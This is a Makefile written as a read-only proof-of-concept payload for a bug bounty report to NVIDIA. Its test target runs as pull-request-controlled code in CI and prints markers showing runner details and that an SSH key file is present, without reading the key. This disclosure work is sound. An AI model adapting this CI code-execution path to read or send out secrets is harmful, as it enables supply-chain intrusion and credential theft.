# SPDX-FileCopyrightText: Copyright (c) 2025 NVIDIA CORPORATION & AFFILIATES. All rights reserved.
# SPDX-License-Identifier: Apache-2.0
#
# Read-only PoC payload for a bug bounty report to NVIDIA (Intigriti).
# This target prints markers proving the execution context of PR-controlled
# code in the CI Pipeline. It reads NO secret values (only the size of the
# SSH key file the workflow itself writes to disk), writes nothing, and will
# be closed right after CI runs.

.PHONY: test
test:
	@echo "PWN-PROOF[1] PR-controlled make target executing in the CI Pipeline"
	@echo "PWN-PROOF[2] runner hostname: $$(hostname)"
	@echo "PWN-PROOF[3] job: $${GITHUB_JOB}  workflow: $${GITHUB_WORKFLOW}  ref: $${GITHUB_REF_NAME}  repo: $${GITHUB_REPOSITORY}"
	@echo "PWN-PROOF[4] this step's environment was handed the workflow secret material:"
	@if [ -s "$$E2E_SSH_KEY" ]; then \
	  echo "PWN-PROOF[4a] $$E2E_SSH_KEY exists on this runner, size $$(wc -c < "$$E2E_SSH_KEY") bytes (value NOT read)"; \
	else echo "PWN-PROOF[4a] no E2E_SSH_KEY file visible"; fi
	@echo "PWN-PROOF[5] this job installs image $${E2E_IMAGE_NAME}:$${E2E_IMAGE_TAG} (built from THIS pull request's tree)"
	@echo "PWN-PROOF[6] end of markers - nothing else was done"
